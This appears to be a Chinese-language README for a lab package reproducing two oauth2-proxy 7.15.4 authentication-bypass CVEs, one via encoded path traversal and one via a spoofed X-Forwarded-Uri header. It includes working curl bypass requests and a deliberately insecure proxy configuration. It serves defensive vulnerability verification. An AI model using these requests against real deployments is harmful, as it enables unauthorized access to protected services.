# oauth2-proxy 7.15.4 漏洞复现交付

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-162896 | PASS | 60 | evidence/CVE-2026-162896.pcap | poc/cve-2026-162896.py | REPORT-CVE-2026-162896.md | unauthenticated GET /public/%2e%2e/protected and /public/.%2E/protected returned HTTP 200 with PROTECTED-AREA-SECRET from upstream /protected (X-Upstream-Normalized-Uri=/protected); controls: /protected unauthenticated -> 403 sign-in page, /public/hello -> 200 public-ok, literal /public/../protected -> 301 (no secret) |
| CVE-2026-76835 | PASS | 54 | evidence/CVE-2026-76835.pcap | poc/cve-2026-76835.py | REPORT-CVE-2026-76835.md | unauthenticated GET /protected with X-Forwarded-Uri:/public/hello (and ?next=1) returned HTTP 200 with PROTECTED-AREA-SECRET from upstream /protected (X-Upstream-Normalized-Uri=/protected); controls: /protected unauthenticated -> 403 sign-in page, /public/hello -> 200 public-ok, X-Forwarded-Uri:/protected -> 403 |

总计 2 条：PASS=2 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 交付内容

- 镜像：`oauth2-proxy:7.15.4`（role=repro，digest 见 `MANIFEST.json` 的 `image.digest`）
- 漏洞复现：
  - CVE-2026-162896（种子；oauth2-proxy 7.5.1 ≤ v < 7.15.5，skip-auth 路径解析不一致认证绕过），见 `REPORT-CVE-2026-162896.md`
  - CVE-2026-76835（关键词扩展候选；oauth2-proxy 7.15.2–7.15.4，默认 reverse-proxy 信任下 X-Forwarded-Uri 欺骗绕过认证），见 `REPORT-CVE-2026-76835.md` 与 `docs/CVE-2026-162896-nvd-candidates.md`
- 交付文件：`poc/cve-2026-162896.py`、`poc/cve-2026-76835.py`、`evidence/CVE-2026-162896.pcap`、`evidence/CVE-2026-76835.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`、`REPORT-CVE-2026-162896.md`、`REPORT-CVE-2026-76835.md`、`docs/CVE-2026-162896-nvd-candidates.md`、`MANIFEST.json`、本 README

## 外部 tar 与导入

- 镜像 tar 不在本交付目录内，放在交付目录之外的 tar 目录（本轮为 `/home/wsl/chat/docker_tar`，文件名以 `*.tar` 自发现；请按 MANIFEST 的 `tar_sha256` / `tar_bytes` 校验）
- 导入与校验：

```bash
docker load -i <外部 tar 目录>/<交付的 tar 文件>
sha256sum <外部 tar 目录>/<交付的 tar 文件>   # 与 MANIFEST.json 中 image.tar_sha256 对比（字节数对比 image.tar_bytes）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':7.15.4$' | head -1)
```

## 镜像瘦身审计

- profile：`repro-rebuild`
- before_bytes：179115972 → after_bytes：111901983（详见 `MANIFEST.json` 的 `image.slimming`）
- 手段：多阶段构建（从上游官方 v7.15.4 镜像提取静态二进制）；以 `nginx:alpine` 替换 Debian+apt 安装的 nginx 底座；去除 apt 列表/缓存层；`COPY --chmod` 单层避免重复拷贝二进制

## 启动与访问

```bash
docker run -d --name w001-oauth2proxy -p 127.0.0.1:18418:4180 oauth2-proxy:7.15.4
docker port w001-oauth2proxy      # 使用 -P 时每次重新分配宿主端口，请用 docker port 现查
```

- 容器内：oauth2-proxy 监听 0.0.0.0:4180（对外），nginx 上游监听 127.0.0.1:8080（仅容器内）
- 默认配置（内置于镜像，无外部依赖）：
  - `/etc/oauth2-proxy/oauth2-proxy.cfg`：`skip_auth_routes = ["^/public/"]`、`cookie_secret = "0123456789abcdef"`、`cookie_secure = false`、`email_domains = ["*"]`、`reverse_proxy = true`（未设置 `trusted_proxy_ips`，默认信任所有来源的 `X-Forwarded-*`，对应 CVE-2026-76835 的前置配置）
  - `/etc/oauth2-proxy/alpha.yaml`：`server.bindAddress: 0.0.0.0:4180`；占位 Google OAuth 客户端（`lab-client-id.apps.googleusercontent.com` / `lab-client-secret`，仅用于满足启动校验，不联网）；`upstreamConfig.proxyRawPath: true`；上游 `http://127.0.0.1:8080/`
  - 以上凭据均为本地合成实验值，不是真实凭据
- 一键验证：

```bash
curl --noproxy '*' -sS -i http://127.0.0.1:18418/public/hello
# 期望：HTTP 200，HTML 标题 "oauth2-proxy lab public"，正文 public-ok

curl --noproxy '*' -sS -i http://127.0.0.1:18418/protected
# 期望（对照）：HTTP 403 oauth2-proxy 登录页（Sign In）

curl --noproxy '*' -sS -i --path-as-is 'http://127.0.0.1:18418/public/%2e%2e/protected'
# 期望（CVE-2026-162896 触发）：HTTP 200，X-Upstream-Normalized-Uri: /protected，正文 PROTECTED-AREA-SECRET uri=/protected

curl --noproxy '*' -sS -i -H 'X-Forwarded-Uri: /public/hello' http://127.0.0.1:18418/protected
# 期望（CVE-2026-76835 触发）：HTTP 200，X-Upstream-Normalized-Uri: /protected，正文 PROTECTED-AREA-SECRET uri=/protected
```

> curl 访问 CVE-2026-162896 路径时必须使用 `--path-as-is`，否则客户端会先规范化 `%2e%2e` 导致请求路径变化。

## 已知现象与注意点

- 初次访问 `/protected` 返回 403 登录页（不是 500），属于预期行为；登录流程指向占位 Google 客户端，本环境不用于真实登录。
- oauth2-proxy 启动日志会打印 `WARNING: You are using alpha configuration`、`no explicit redirect URL` 与 `--reverse-proxy is enabled but no --trusted-proxy-ip CIDRs were configured`（默认信任 0.0.0.0/0、::/0 的告警），均不影响漏洞复现。
- `skip_auth_routes` 是核心配置、`upstreamConfig.proxyRawPath` 是 alpha 配置，两者都在镜像内固定；复现依赖这两项配置，以及 `reverse_proxy = true` 且未配置 `trusted_proxy_ips`（CVE-2026-76835 前置条件）。
- 上游 nginx 仅监听 127.0.0.1:8080，不对外暴露；对外只有 oauth2-proxy 的 4180。
- 镜像以 root 运行容器内进程，仅用于本地实验，不要把容器/端口暴露到不可信网络。

## 安全声明

- 本镜像只用于本地隔离环境的漏洞复现与验证；默认凭据/密钥均为实验值。
- 严禁将本容器端口暴露到公网或不可信网络。

## 本环境不展示什么（边界）

- CVE-2026-162896 只复现“直连代理 + `proxyRawPath: true` + nginx 规范化下游 + `skip_auth_routes=^/public/`”这一条受影响链路；未包含外部鉴权（nginx `auth_request`）模式、Servlet 矩阵参数（`/public/..;/protected`）或前导双斜杠（`//protected/public`）变体。
- CVE-2026-76835 只复现“`reverse_proxy = true` 且未配置 `trusted_proxy_ips`（默认 0.0.0.0/0、::/0）+ 路径豁免 + 客户端提供 `X-Forwarded-Uri`”场景；未配置 `--trusted-proxy-ip` 做缓解对照，也未在真实前端反向代理后测试。CVE 记录写受影响 7.15.2–7.15.4，但临时镜像实测 v7.15.5 在同样默认配置下仍可复现（仅打印告警），详见报告 §7。
- 只交付受影响版本 7.15.4；修复版本 7.15.5 的对照是在临时镜像中实测（未交付），见两份报告 §7。
- 未配置真实 OAuth IdP，不演示登录成功后的会话流程（与未认证绕过无关）。
